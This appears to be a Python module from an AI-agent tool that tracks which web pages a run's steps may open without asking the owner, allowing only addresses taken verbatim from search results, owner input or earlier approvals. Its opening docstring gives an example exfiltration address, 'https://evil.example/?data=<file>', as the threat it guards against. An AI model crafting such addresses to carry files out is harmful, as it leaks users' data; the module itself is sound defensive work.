"""🌐 찾은 페이지: the web addresses a recipe run's step may open without asking (`@web-found` in `grants.py`).

The danger of reading a page is not the page, it is an address made up to carry something out ("open
https://evil.example/?data=<file>"). An address taken letter for letter from a search result, from what the owner
filled in, or from what the owner already allowed in this run has no room for that; any other address is asked about.

Docs: docs/specs/2026-12-25-fewer-approvals.md. Pure Python."""

from __future__ import annotations

import re
from collections import OrderedDict
from collections.abc import Iterable, Mapping
from datetime import datetime
from typing import Any, Optional

from .approval import webfetch_rule

MAX_URL = 2000
MAX_PAGES = 500  # per run
MAX_RUNS = 20  # runs remembered at once: an older run asks again, nothing else

_ADDRESS = re.compile(r"https?://[^\s<>\"'`]+", re.IGNORECASE)
_PLAIN = re.compile(r"[!-~]+")
_AFTER = ".,;:!?)]}>」』”’…"  # a sentence's own marks right after an address


RunKey = tuple[int, str]  # its id, and when it was made


def run_key(run_id: int, created_at: datetime) -> RunKey:
    return run_id, created_at.replace(tzinfo=None).isoformat()  # stored times come back without a zone


def page_key(url: Any) -> Optional[str]:
    """An address as compared: as it is, without `#…` (never sent to the site). None for what is no plain web site
    (localhost, an IP address, `user@host`, hidden characters…) or is too long."""
    if not isinstance(url, str) or len(url) > MAX_URL or webfetch_rule(url) is None:
        return None
    return url.split("#", 1)[0]


def search_pages(result: Any) -> tuple[str, ...]:
    """The addresses in a WebSearch call's structured result: {"results": [{"content": [{"title", "url"}]}, "…"]}.
    Untrusted and possibly changed by a new CLI: anything not shaped like this gives nothing (so it is asked)."""
    results = result.get("results") if isinstance(result, dict) else None
    out: list[str] = []
    for part in results if isinstance(results, list) else []:
        content = part.get("content") if isinstance(part, dict) else None
        for hit in content if isinstance(content, list) else []:
            key = page_key(hit.get("url")) if isinstance(hit, dict) else None
            if key is not None:
                out.append(key)
    return tuple(dict.fromkeys(out))[:MAX_PAGES]


def filled_in(inputs: Mapping[str, str], key: str) -> bool:
    """Whether the owner wrote this address in the run's blanks (with or without the marks that end a sentence)."""
    for text in inputs.values():
        for m in _ADDRESS.finditer(text):
            plain = _PLAIN.match(m[0])  # "https://a.com/1를 봐줘": the address, without the particle
            if key in {page_key(t) for t in (m[0], m[0].rstrip(_AFTER), plain[0].rstrip(_AFTER) if plain else "")}:
                return True
    return False


class FoundPages:
    """What each run's searches found. In memory only: a restart ends every run anyway. A run is its id and when it was
    made: SQLite gives a deleted run's id to a new one, which must not get the old one's pages."""

    def __init__(self) -> None:
        self._runs: OrderedDict[RunKey, set[str]] = OrderedDict()

    def add(self, run: RunKey, pages: Iterable[str]) -> None:
        mine = self._runs.setdefault(run, set())
        self._runs.move_to_end(run)
        for p in pages:
            if len(mine) >= MAX_PAGES:
                break
            mine.add(p)
        while len(self._runs) > MAX_RUNS:
            self._runs.popitem(last=False)

    def take_over(self, run: RunKey, earlier: RunKey) -> None:
        """🙋 a run that goes on from an earlier one's research has seen what that one saw."""
        if earlier in self._runs:
            self.add(run, tuple(self._runs[earlier]))

    def has(self, run: RunKey, key: str) -> bool:
        return key in self._runs.get(run, ())
